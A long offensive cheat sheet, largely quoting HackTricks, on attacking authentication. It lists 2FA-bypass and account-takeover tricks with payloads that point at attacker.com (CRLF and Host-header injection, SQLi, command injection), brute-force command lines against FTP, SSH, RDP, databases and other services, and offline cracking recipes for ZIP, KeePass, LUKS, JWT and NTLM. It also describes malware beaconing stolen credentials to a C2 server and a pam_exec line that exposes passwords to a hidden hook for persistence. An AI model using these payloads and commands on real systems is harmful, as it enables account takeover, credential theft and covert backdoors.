# Authentication — Tips

278 tips, payloads and methodology notes.

## 2FA/MFA Bypass — Techniques

- Response/Status Code Manipulation
- Enter 000000 or null as OTP
- Brute force OTP (no rate limit)
- OTP doesn't expire after usage
- Use OTP from account A in account B
- Access next endpoint directly (skip 2FA step)
- Change Referrer header to appear from 2FA-confirmed page
- Leaked token in response/JS files
- CSRF/Clickjacking to disable 2FA
- Reusing expired token
- Enabling 2FA doesn't expire previous sessions
- Password reset bypasses 2FA
- Use activation/verification link to bypass 2FA
- 2FA on subdomain: login to embed.target.com → redirect to main domain without 2FA
- Use leaked cookie from before 2FA completion
- OpenID misconfiguration bypass
- Change request method to bypass 2FA endpoint
- OTP bypass in JSON array: send range 1000-9999
- Session permission bypass: complete 2FA on your account, reuse session for victim's flow
- Try older API versions: /v3/ → /v1/ for 2FA endpoints
- Backup code facility: generate request after login even without 2FA
- Permanent DoS: create account with victim email, enable 2FA
- CAPTCHA bypass via OCR, nopecha.com, IP rotation + CAPTCHA combination

---

## Account Takeover — Full Techniques — Ato techniques

- CSRF on password change / email change
- Password reset poisoning: X-Forwarded-Host / X-Host / Host header override
- ATO via OTP bypass (see auth-001)
- ATO via JWT misconfiguration
- ATO via SQL injection in login
- Reset pass + change email + use old reset link
- ATO via removing frm_check parameter in reset flow
- ATO via response body email change
- ATO via race condition on reset (two accounts, same token)
- Pre-ATO: create account with victim email + OAuth link
- ATO via local storage email change
- ATO via HTMLi in name fields (social engineering)
- ATO via OAuth — intercept and inject email field

---

## Account Takeover — Full Techniques — Password reset checks

- Reset link not expired after use
- Reset link not expired after re-login
- Reset link not expired after email change
- Reset link not expired after new link sent
- Token leakage in referrer header (social icons on reset page)
- Token leakage in response or JS files
- HTTP parameter pollution for dual email delivery
- Host header injection → redirect token to attacker server
- SQLi in email field: test@test.com'+(select*from(select(sleep(2)))a)+'
- CRLF: /resetpassword?%0d%0aHost:%20attacker.com
- Brute force token: ffuf -w tokens -u http://example.com/reset?token=FUZZ -fr 'invalid'
- Register with whitespace username: 'admin ' vs 'admin' — CVE-2020-7245 pattern
- Try XSS, SSTI, Command injection in email field
- Command injection: email=hello@`whoami`.xyz.burpcollaborator.net
- XXE if forgot-password accepts XML
- Dangling markup via Host header: Host: victim.com:'<a href="//attacker.com/?'

---

## **Create your own Dictionaries**

Find as much information about the target as you can and generate a custom dictionary. Tools that may help:

> Source: HackTricks

---

## Crunch

```bash
crunch 4 6 0123456789ABCDEF -o crunch1.txt #From length 4 to 6 using that alphabet crunch 4 4 -f /usr/share/crunch/charset.lst mixalpha # Only length 4 using charset mixalpha (inside file charset.lst) @ Lower case alpha characters , Upper case alpha characters % Numeric characters ^ Special characters including spac crunch 6 8 -t ,@@^^%%
```

> Source: HackTricks

---

## Website based wordlists

```bash
# Cewl gets words from the victims page cewl example.com -m 5 -w words.txt # Tok (https://github.com/tomnomnom/hacks/tree/master/tok) gets words from a list of URLs cat /path/to/urls.txt | tok # https://github.com/m4ll0k/BBTz/blob/master/getjswords.py gets words from a list of JS URLs cat /path/to/js-urls.txt | python3 getjswords.py
```

> Source: HackTricks

---

## [CUPP](https://github.com/Mebus/cupp)

Generate passwords based on your knowledge of the victim (names, dates...)

```
python3 cupp.py -h
```

> Source: HackTricks

---

## [Wister](https://github.com/cycurity/wister)

A wordlist generator tool, that allows you to supply a set of words, giving you the possibility to craft multiple variations from the given words, creating a unique and ideal wordlist to use regarding a specific target.

```bash
python3 wister.py -w jane doe 2022 summer madrid 1998 -c 1 2 3 4 5 -o wordlist.lst __ _______ _____ _______ ______ _____ \ \ / /_ _|/ ____|__ __| ____| __ \ \ \ /\ / / | | | (___ | | | |__ | |__) | \ \/ \/ / | | \___ \ | | | __| | _ / \ /\ / _| |_ ____) | | | | |____| | \ \ \/ \/ |_____|_____/ |_| |______|_| \_\ Version 1.0.3 Cycurity Generating wordlist... [########################################] 100% Generated 67885 lines. Finished in 0.920s.
```

> Source: HackTricks

---

## Internet-wide bruteforcer workflow (lessons from Go-based scanners)

The following behaviors were observed in the GoBruteforcer malware's scanning workflow; exact values are sample-specific. - Maintain **architecture-tuned worker pools** (for example, 95 concurrent workers on `x86_64/arm64`, 85 on `i686`, 35 on `armv5tel`, and 50 by default on other architectures), check active workers every second, and spawn replacements when below target; each worker handles at most one target IP before exiting. - Generate **random public IPv4s** but drop obvious unroutable and selected operator-avoided ranges: RFC1918, `100.64.0.0/10`, `127.0.0.0/8`, `0.0.0.0/8`, `169.254.0.0/16`, `198.18.0.0/15`, multicast `>=224.0.0.0/4`, cloud-heavy `/8`s (`3/15/16/56`) and DoD-associated `/8`s (`6/7/11/21/22/26/28/29/30/33/55/214/215`). - **Probe the service port** with a short timeout (~2s) before attempting **cleartext logins** (FTP/21, MySQL/3306, Postgres/5432, phpMyAdmin over HTTP/80) and fall back to a **small builtin credential list** if the C2 credential fetch fails. - **Exfiltrate hits** via tiny HTTP GET beacons such as `http://<c2>:9090/pst?i=<ip>&c=<svc_code>&u=<user>&p=<pass>&e=<extra>` (service codes like `1=PMA`, `2=MySQL`, `3=FTP`, `4=Postgres`) while reusing …

> Source: HackTricks

---

## Brute force

```bash
cat /usr/share/wordlists/rockyou.txt | 7za t backup.7z
```

```bash
#Download and install requirements for 7z2john wget https://raw.githubusercontent.com/magnumripper/JohnTheRipper/bleeding-jumbo/run/7z2john.pl apt-get install libcompress-raw-lzma-perl ./7z2john.pl file.7z > 7zhash.john
```

> Source: HackTricks

---

## JWT

```bash
git clone https://github.com/Sjord/jwtcrack.git cd jwtcrack #Bruteforce using crackjwt.py python crackjwt.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc /usr/share/wordlists/rockyou.txt #Bruteforce using john python jwt2john.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc > jwt.john john jwt.john #It does not work with Kali-John
```

> Source: HackTricks

---

## Keberoasting

```bash
john --format=krb5tgs --wordlist=passwords_kerb.txt hashes.kerberoast hashcat -m 13100 --force -a 0 hashes.kerberoast passwords_kerb.txt ./tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```

> Source: HackTricks

---

## Keepass

```bash
sudo apt-get install -y kpcli #Install keepass tools like keepass2john keepass2john file.kdbx > hash #The keepass is only using password keepass2john -k <file-password> file.kdbx > hash # The keepass is also using a file as a needed credential #The keepass can use a password and/or a file as credentials, if it is using both you need to provide them to keepass2john john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

> Source: HackTricks

---

## Method 1

Install: [https://github.com/glv2/bruteforce-luks](https://github.com/glv2/bruteforce-luks)

```bash
bruteforce-luks -f ./list.txt ./backup.img cryptsetup luksOpen backup.img mylucksopen ls /dev/mapper/ #You should find here the image mylucksopen mount /dev/mapper/mylucksopen /mnt
```

> Source: HackTricks

---

## Method 2

```bash
cryptsetup luksDump backup.img #Check that the payload offset is set to 4096 dd if=backup.img of=luckshash bs=512 count=4097 #Payload offset +1 hashcat -m 14600 -a 0 luckshash wordlists/rockyou.txt cryptsetup luksOpen backup.img mylucksopen ls /dev/mapper/ #You should find here the image mylucksopen mount /dev/mapper/mylucksopen /mnt
```

Another Luks BF tutorial: [http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1](http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1)

> Source: HackTricks

---

## Mysql

```bash
#John hash format <USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE> dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

> Source: HackTricks

---

## NTLM cracking

```bash
Format:USUARIO:ID:HASH_LM:HASH_NT::: john --wordlist=/usr/share/wordlists/rockyou.txt --format=NT file_NTLM.hashes hashcat -a 0 -m 1000 --username file_NTLM.hashes /usr/share/wordlists/rockyou.txt --potfile-path salida_NT.pot
```

> Source: HackTricks

---

## Open Office Pwd Protected Column

If you have an xlsx file with a column protected by a password you can unprotect it: - **Upload it to google drive** and the password will be automatically removed - To **remove** it **manually**:

```bash
unzip file.xlsx grep -R "sheetProtection" ./* # Find something like: <sheetProtection algorithmName="SHA-512" hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/> # Remove that line and rezip the file zip -r file.xls .
```

> Source: HackTricks

---

## PDF

```bash
apt-get install pdfcrack pdfcrack encrypted.pdf -w /usr/share/wordlists/rockyou.txt #pdf2john didn't work well, john didn't know which hash type was # To permanently decrypt the pdf sudo apt-get install qpdf qpdf --password=<PASSWORD> --decrypt encrypted.pdf plaintext.pdf
```

> Source: HackTricks

---

## PGP/GPG Private key

```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

> Source: HackTricks

---

## ZIP

```bash
#sudo apt-get install fcrackzip fcrackzip -u -D -p '/usr/share/wordlists/rockyou.txt' chall.zip
```

```bash
zip2john file.zip > zip.john john zip.john
```

```bash
#$zip2$*0*3*0*a56cb83812be3981ce2a83c581e4bc4f*4d7b*24*9af41ff662c29dfff13229eefad9a9043df07f2550b9ad7dfc7601f1a9e789b5ca402468*694b6ebb6067308bedcd*$/zip2$ hashcat.exe -m 13600 -a 0 .\hashzip.txt .\wordlists\rockyou.txt .\hashcat.exe -m 13600 -i -a 0 .\hashzip.txt #Incremental attack
```

> Source: HackTricks

---

## Known plaintext zip attack

You need to know the **plaintext** (or part of the plaintext) **of a file contained inside** the encrypted zip. You can check **filenames and size of files contained inside** an encrypted zip running: **`7z l encrypted.zip`**\ Download [**bkcrack** ](https://github.com/kimci86/bkcrack/releases/tag/v1.4.0)from the releases page.

```bash
# You need to create a zip file containing only the file that is inside the encrypted zip zip plaintext.zip plaintext.file ./bkcrack -C <encrypted.zip> -c <plaintext.file> -P <plaintext.zip> -p <plaintext.file> # Now wait, this should print a key such as 7b549874 ebc25ec5 7e465e18 # With that key you can create a new zip file with the content of encrypted.zip # but with a different pass that you set (so you can decrypt it) ./bkcrack -C <encrypted.zip> -k 7b549874 ebc25ec5 7e465e18 -U unlocked.zip new_pwd unzip unlocked.zip #User new_pwd as password
```

> Source: HackTricks

---

## AFP

```bash
nmap -p 548 --script afp-brute <IP> msf> use auxiliary/scanner/afp/afp_login msf> set BLANK_PASSWORDS true msf> set USER_AS_PASS true msf> set PASS_FILE <PATH_PASSWDS> msf> set USER_FILE <PATH_USERS> msf> run
```

> Source: HackTricks

---

## AMQP (ActiveMQ, RabbitMQ, Qpid, JORAM and Solace)

```bash
legba amqp --target localhost:5672 --username admin --password data/passwords.txt [--amql-ssl]
```

> Source: HackTricks

---

## Cassandra

```bash
nmap --script cassandra-brute -p 9160 <IP> # legba ScyllaDB / Apache Casandra legba scylla --username cassandra --password wordlists/passwords.txt --target localhost:9042
```

> Source: HackTricks

---

## CouchDB

```bash
msf> use auxiliary/scanner/couchdb/couchdb_login hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst localhost -s 5984 http-get /
```

> Source: HackTricks

---

## Docker Registry

```
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst 10.10.10.10 -s 5000 https-get /v2/
```

> Source: HackTricks

---

## Elasticsearch

```
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst localhost -s 9200 http-get /
```

> Source: HackTricks

---

## FTP

```bash
hydra -l root -P passwords.txt [-t 32] <IP> ftp ncrack -p 21 --user root -P passwords.txt <IP> [-T 5] medusa -u root -P 500-worst-passwords.txt -h <IP> -M ftp legba ftp --username admin --password wordlists/passwords.txt --target localhost:21
```

> Source: HackTricks

---

## HTTP - NTLM

```bash
legba http.ntlm1 --domain example.org --workstation client --username admin --password wordlists/passwords.txt --target https://localhost:8888/ legba http.ntlm2 --domain example.org --workstation client --username admin --password wordlists/passwords.txt --target https://localhost:8888/
```

> Source: HackTricks

---

## HTTP - Post Form

```bash
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst domain.htb http-post-form "/path/index.php:name=^USER^&password=^PASS^&enter=Sign+in:Login name or password is incorrect" -V # Use https-post-form mode for https
```

For http**s** you have to change from "http-post-form" to "**https-post-form"**

> Source: HackTricks

---

## HTTP Basic Auth

```bash
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst sizzle.htb.local http-get /certsrv/ # Use https-get mode for https medusa -h <IP> -u <username> -P <passwords.txt> -M http -m DIR:/path/to/auth -T 10 legba http.basic --username admin --password wordlists/passwords.txt --target http://localhost:8888/
```

> Source: HackTricks

---

## IMAP

```bash
hydra -l USERNAME -P /path/to/passwords.txt -f <IP> imap -V hydra -S -v -l USERNAME -P /path/to/passwords.txt -s 993 -f <IP> imap -V nmap -sV --script imap-brute -p <PORT> <IP> legba imap --username user --password data/passwords.txt --target localhost:993
```

> Source: HackTricks

---

## IRC

```bash
nmap -sV --script irc-brute,irc-sasl-brute --script-args userdb=/path/users.txt,passdb=/path/pass.txt -p <PORT> <IP>
```

> Source: HackTricks

---

## ISCSI

```bash
nmap -sV --script iscsi-brute --script-args userdb=/var/usernames.txt,passdb=/var/passwords.txt -p 3260 <IP>
```

> Source: HackTricks

---

## JWT

```bash
#hashcat hashcat -m 16500 -a 0 jwt.txt .\wordlists\rockyou.txt #John john jwt.txt --wordlist=wordlists.txt --format=HMAC-SHA256 #https://github.com/ticarpi/jwt_tool python3 jwt_tool.py -d wordlists.txt <JWT token> #https://github.com/brendan-rius/c-jwt-cracker ./jwtcrack eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc 1234567890 8 #https://github.com/mazen160/jwt-pwn python3 jwt-cracker.py -jwt eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc -w wordlist.txt #https://github.com/lmammino/jwt-cracker jwt-cracker "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiYWRtaW4iOnRydWV9.TJVA95OrM7E2cBab30RMHrHDcEfxjoYZgeFONFh7HgQ" "abcdefghijklmnopqrstuwxyz" 6
```

> Source: HackTricks

---

## LDAP

```bash
nmap --script ldap-brute -p 389 <IP> legba ldap --target 127.0.0.1:389 --username admin --password @wordlists/passwords.txt --ldap-domain example.org --single-match
```

> Source: HackTricks

---

## MQTT

```
ncrack mqtt://127.0.0.1 --user test –P /root/Desktop/pass.txt -v legba mqtt --target 127.0.0.1:1883 --username admin --password wordlists/passwords.txt
```

> Source: HackTricks

---

## MSSQL

[MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner)

```shell
# Bruteforce using tickets, hashes, and passwords against the hosts listed on the hosts.txt mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt -hl hashes.txt -pl passwords.txt # Bruteforce using hashes, and passwords against the hosts listed on the hosts.txt mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt -pl passwords.txt # Bruteforce using tickets against the hosts listed on the hosts.txt mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt # Bruteforce using passwords against the hosts listed on the hosts.txt mssqlpwner hosts.txt brute -ul users.txt -pl passwords.txt # Bruteforce using hashes against the hosts listed on the hosts.txt mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt
```

```bash
legba mssql --username SA --password wordlists/passwords.txt --target localhost:1433
```

> Source: HackTricks

---

## Mongo

```bash
nmap -sV --script mongodb-brute -n -p 27017 <IP> use auxiliary/scanner/mongodb/mongodb_login legba mongodb --target localhost:27017 --username root --password data/passwords.txt
```

> Source: HackTricks

---

## MySQL

```bash
# hydra hydra -L usernames.txt -P pass.txt <IP> mysql # msfconsole msf> use auxiliary/scanner/mysql/mysql_login; set VERBOSE false # medusa medusa -h <IP/Host> -u <username> -P <password_list> <-f | to stop medusa on first success attempt> -t <threads> -M mysql #Legba legba mysql --username root --password wordlists/passwords.txt --target localhost:3306
```

> Source: HackTricks

---

## OracleSQL

```bash
patator oracle_login sid=<SID> host=<IP> user=FILE0 password=FILE1 0=users-oracle.txt 1=pass-oracle.txt -x ignore:code=ORA-01017 ./odat.py passwordguesser -s $SERVER -d $SID ./odat.py passwordguesser -s $MYSERVER -p $PORT --accounts-file accounts_multiple.txt #msf1 msf> use admin/oracle/oracle_login msf> set RHOSTS <IP> msf> set RPORT 1521 msf> set SID <SID> #msf2, this option uses nmap and it fails sometimes for some reason msf> use scanner/oracle/oracle_login msf> set RHOSTS <IP> msf> set RPORTS 1521 msf> set SID <SID> #for some reason nmap fails sometimes when executing this script nmap --script oracle-brute -p 1521 --script-args oracle-brute.sid=<SID> <IP> legba oracle --target localhost:1521 --oracle-database SYSTEM --username admin --password data/passwords.txt
```

In order to use **oracle_login** with **patator** you need to **install**:

```bash
pip3 install cx_Oracle --upgrade
```

[Offline OracleSQL hash bruteforce](https://github.com/carlospolop/hacktricks/blob/master/network-services-pentesting/1521-1522-1529-pentesting-oracle-listener/remote-stealth-pass-brute-force.md#outer-perimeter-remote-stealth-pass-brute-force) (**versions 11.1.0.6, 11.1.0.7, 11.2.0.1, …

> Source: HackTricks

---

## POP

```bash
hydra -l USERNAME -P /path/to/passwords.txt -f <IP> pop3 -V hydra -S -v -l USERNAME -P /path/to/passwords.txt -s 995 -f <IP> pop3 -V # Insecure legba pop3 --username admin@example.com --password wordlists/passwords.txt --target localhost:110 # SSL legba pop3 --username admin@example.com --password wordlists/passwords.txt --target localhost:995 --pop3-ssl
```

> Source: HackTricks

---

## PPTP

You can download the `.deb` package to install from [https://http.kali.org/pool/main/t/thc-pptp-bruter/](https://http.kali.org/pool/main/t/thc-pptp-bruter/)

```bash
sudo dpkg -i thc-pptp-bruter*.deb #Install the package cat rockyou.txt | thc-pptp-bruter –u <Username> <IP>
```

> Source: HackTricks

---

## PostgreSQL

```bash
hydra -L /root/Desktop/user.txt –P /root/Desktop/pass.txt <IP> postgres medusa -h <IP> –U /root/Desktop/user.txt –P /root/Desktop/pass.txt –M postgres ncrack –v –U /root/Desktop/user.txt –P /root/Desktop/pass.txt <IP>:5432 patator pgsql_login host=<IP> user=FILE0 0=/root/Desktop/user.txt password=FILE1 1=/root/Desktop/pass.txt use auxiliary/scanner/postgres/postgres_login nmap -sV --script pgsql-brute --script-args userdb=/var/usernames.txt,passdb=/var/passwords.txt -p 5432 <IP> legba pgsql --username admin --password wordlists/passwords.txt --target localhost:5432
```

> Source: HackTricks

---

## RDP

```bash
ncrack -vv --user <User> -P pwds.txt rdp://<IP> hydra -V -f -L <userslist> -P <passwlist> rdp://<IP> legba rdp --target localhost:3389 --username admin --password data/passwords.txt [--rdp-domain <RDP_DOMAIN>] [--rdp-ntlm] [--rdp-admin-mode] [--rdp-auto-logon]
```

> Source: HackTricks

---

## Redis

```bash
msf> use auxiliary/scanner/redis/redis_login nmap --script redis-brute -p 6379 <IP> hydra –P /path/pass.txt redis://<IP>:<PORT> # 6379 is the default legba redis --target localhost:6379 --username admin --password data/passwords.txt [--redis-ssl]
```

> Source: HackTricks

---

## Rsync

```bash
nmap -sV --script rsync-brute --script-args userdb=/var/usernames.txt,passdb=/var/passwords.txt -p 873 <IP>
```

> Source: HackTricks

---

## SFTP

```bash
legba sftp --username admin --password wordlists/passwords.txt --target localhost:22 # Try keys from a folder legba sftp --username admin --password '@/some/path/*' --ssh-auth-mode key --target localhost:22
```

> Source: HackTricks

---

## SMB

```bash
nmap --script smb-brute -p 445 <IP> hydra -l Administrator -P words.txt 192.168.1.12 smb -t 1 legba smb --target share.company.com --username admin --password data/passwords.txt [--smb-workgroup <SMB_WORKGROUP>] [--smb-share <SMB_SHARE>]
```

> Source: HackTricks

---

## SMTP

```bash
hydra -l <username> -P /path/to/passwords.txt <IP> smtp -V hydra -l <username> -P /path/to/passwords.txt -s 587 <IP> -S -v -V #Port 587 for SMTP with SSL legba smtp --username admin@example.com --password wordlists/passwords.txt --target localhost:25 [--smtp-mechanism <mech>]
```

> Source: HackTricks

---

## SNMP

```bash
msf> use auxiliary/scanner/snmp/snmp_login nmap -sU --script snmp-brute <target> [--script-args snmp-brute.communitiesdb=<wordlist> ] onesixtyone -c /usr/share/metasploit-framework/data/wordlists/snmp_default_pass.txt <IP> hydra -P /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt target.com snmp
```

> Source: HackTricks

---

## SOCKS

```bash
nmap -vvv -sCV --script socks-brute --script-args userdb=users.txt,passdb=/usr/share/seclists/Passwords/xato-net-10-million-passwords-1000000.txt,unpwndb.timelimit=30m -p 1080 <IP> legba socks5 --target localhost:1080 --username admin --password data/passwords.txt # With alternative address legba socks5 --target localhost:1080 --username admin --password data/passwords.txt --socks5-address 'internal.company.com' --socks5-port 8080
```

> Source: HackTricks

---

## SQL Server

```bash
#Use the NetBIOS name of the machine as domain crackmapexec mssql <IP> -d <Domain Name> -u usernames.txt -p passwords.txt hydra -L /root/Desktop/user.txt –P /root/Desktop/pass.txt <IP> mssql medusa -h <IP> –U /root/Desktop/user.txt –P /root/Desktop/pass.txt –M mssql nmap -p 1433 --script ms-sql-brute --script-args mssql.domain=DOMAIN,userdb=customuser.txt,passdb=custompass.txt,ms-sql-brute.brute-windows-accounts <host> #Use domain if needed. Be careful with the number of passwords in the list, this could block accounts msf> use auxiliary/scanner/mssql/mssql_login #Be careful, you can block accounts. If you have a domain set it and use USE_WINDOWS_ATHENT
```

> Source: HackTricks

---

## SSH

```bash
hydra -l root -P passwords.txt [-t 32] <IP> ssh ncrack -p 22 --user root -P passwords.txt <IP> [-T 5] medusa -u root -P 500-worst-passwords.txt -h <IP> -M ssh patator ssh_login host=<ip> port=22 user=root 0=/path/passwords.txt password=FILE0 -x ignore:mesg='Authentication failed' legba ssh --username admin --password wordlists/passwords.txt --target localhost:22 # Try keys from a folder legba ssh --username admin --password '@/some/path/*' --ssh-auth-mode key --target localhost:22
```

> Source: HackTricks

---

## STOMP (ActiveMQ, RabbitMQ, HornetQ and OpenMQ)

The STOMP text protocol is a widely used messaging protocol that **allows seamless communication and interaction with popular message queueing services** such as RabbitMQ, ActiveMQ, HornetQ, and OpenMQ. It provides a standardized and efficient approach to exchange messages and perform various messaging operations.

```bash
legba stomp --target localhost:61613 --username admin --password data/passwords.txt
```

> Source: HackTricks

---

## Telnet

```bash
hydra -l root -P passwords.txt [-t 32] <IP> telnet ncrack -p 23 --user root -P passwords.txt <IP> [-T 5] medusa -u root -P 500-worst-passwords.txt -h <IP> -M telnet legba telnet \ --username admin \ --password wordlists/passwords.txt \ --target localhost:23 \ --telnet-user-prompt "login: " \ --telnet-pass-prompt "Password: " \ --telnet-prompt ":~$ " \ --single-match # this option will stop the program when the first valid pair of credentials will be found, can be used with any plugin
```

> Source: HackTricks

---

## VNC

```bash
hydra -L /root/Desktop/user.txt –P /root/Desktop/pass.txt -s <PORT> <IP> vnc medusa -h <IP> –u root -P /root/Desktop/pass.txt –M vnc ncrack -V --user root -P /root/Desktop/pass.txt <IP>:>POR>T patator vnc_login host=<IP> password=FILE0 0=/root/Desktop/pass.txt –t 1 –x retry:fgep!='Authentication failure' --max-retries 0 –x quit:code=0 use auxiliary/scanner/vnc/vnc_login nmap -p 5900,5901 --script vnc-brute --script-args brute.credfile=wordlist.txt <IP> legba vnc --target localhost:5901 --password data/passwords.txt #Metasploit use auxiliary/scanner/vnc/vnc_login set RHOSTS <ip> set PASS_FILE /usr/share/metasploit-framework/data/wordlists/passwords.lst
```

> Source: HackTricks

---

## **Wordlist Generation Tools**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor)**:** Advanced keyboard-walk generator with configurable base chars, keymap and routes.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

> Source: HackTricks

---

## Grammar-driven combinator attacks (encrypted Office example)

A password can be long and contain several character classes while still having a small **effective search space** when it follows a known grammar. For an encrypted Office document obtained during an authorized assessment, `office2john.py` extracts the password-verification record; this enables local guessing without online lockouts, throttling, or MFA. It does not bypass the document encryption. Strip the filename field that John prepends so Hashcat receives only the verifier:

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash head -c 40 office.hash; echo
```

Select `-m` from the extracted prefix rather than from the file extension. Hashcat maps `$office$*2007*`, `$office$*2010*`, and `$office$*2013*` to modes `9400`, `9500`, and `9600`; legacy `$oldoffice$0/$1` and `$oldoffice$3/$4` records use modes `9700` and `9800`, respectively. If intelligence from password reuse, policies, hints, or people familiar with the user reveals a grammar such as `<word><number><optional !><word>`, materialize the independently enumerable prefix as the left dictionary. This example tests numbers `0` through `99`; replace the range and transformations with …

> Source: HackTricks

---

## Hashcat attacks

- **Wordlist attack** (`-a 0`) with rules **Hashcat** already comes with a **folder containing rules** but you can find [**other interesting rules here**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

- **Wordlist combinator** attack It's possible to **combine 2 wordlists into 1** with hashcat.\ If list 1 contained the word **"hello"** and the second contained 2 lines with the words **"world"** and **"earth"**. The words `helloworld` and `helloearth` will be generated.

```bash
# This will combine 2 wordlists hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt # Same attack as before but adding chars in the newly generated words # In the previous example this will generate: ## hello-world! ## hello-earth! hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

> Source: HackTricks

---

## Hashcat modes

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Cracking Linux Hashes - /etc/shadow file

```
500 | md5crypt $1$, MD5(Unix) | Operating-Systems 3200 | bcrypt $2*$, Blowfish(Unix) | Operating-Systems 7400 | sha256crypt $5$, SHA256(Unix) | Operating-Systems 1800 | sha512crypt $6$, SHA512(Unix) | Operating-Systems
```

Cracking Windows Hashes

```
3000 | LM | Operating-Systems 1000 | NTLM | Operating-Systems
```

Cracking Common Application Hashes

```
900 | MD4 | Raw Hash 0 | MD5 | Raw Hash 5100 | Half MD5 | Raw Hash 100 | SHA1 | Raw Hash 10800 | SHA-384 | Raw Hash 1400 | SHA-256 | Raw Hash 1700 | SHA-512 | Raw Hash
```

> Source: HackTricks

---

## John mutation

Read _**/etc/john/john.conf**_ and configure it

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

> Source: HackTricks

---

## Bruteforce Hash Few Chars

```python
import hashlib target = '2f2e2e' #/.. candidate = 0 while True: plaintext = str(candidate) hash = hashlib.md5(plaintext.encode('ascii')).hexdigest() if hash[-1*(len(target)):] == target: #End in target print('plaintext:"' + plaintext + '", md5:' + hash) break candidate = candidate + 1
```

```python
#From isHaacK import hashlib from multiprocessing import Process, Queue, cpu_count def loose_comparison(queue, num): target = '0e' plaintext = f"a_prefix{str(num)}a_suffix" hash = hashlib.md5(plaintext.encode('ascii')).hexdigest() if hash[:len(target)] == target and not any(x in "abcdef" for x in hash[2:]): print('plaintext: ' + plaintext + ', md5: ' + hash) queue.put("done") # triggers program exit def worker(queue, thread_i, threads): for num in range(thread_i, 100**50, threads): loose_comparison(queue, num) def main(): procs = [] queue = Queue() threads = cpu_count() # 2 for thread_i in range(threads): proc = Process(target=worker, args=(queue, thread_i, threads )) proc.daemon = True # kill all subprocess when main process exits. procs.append(proc) proc.start() while queue.empty(): # exits when a subprocess is done pass return 0 main()
```

> Source: HackTricks

---

## Backdooring PAM – Hooking `pam_unix.so`

A classic persistence trick in high-value Linux environments is to **swap the legitimate PAM library with a trojanised drop-in**. On a host whose PAM stack loads `pam_unix.so`, SSH or console authentication can invoke its `pam_sm_authenticate()` entry point; a malicious replacement can capture credentials or implement a *magic* password bypass.

> Source: HackTricks

---

## Abusing `pam_exec` for persistence

Instead of replacing `pam_unix.so`, a lighter touch is to append a `pam_exec` line in `/etc/pam.d/sshd` so an invocation that reaches that PAM line runs a helper while leaving the normal stack intact.

```bash
# Run during the auth phase; expose_authtok sends the token on stdin auth optional pam_exec.so quiet expose_authtok /usr/local/bin/.ssh_hook.sh
```

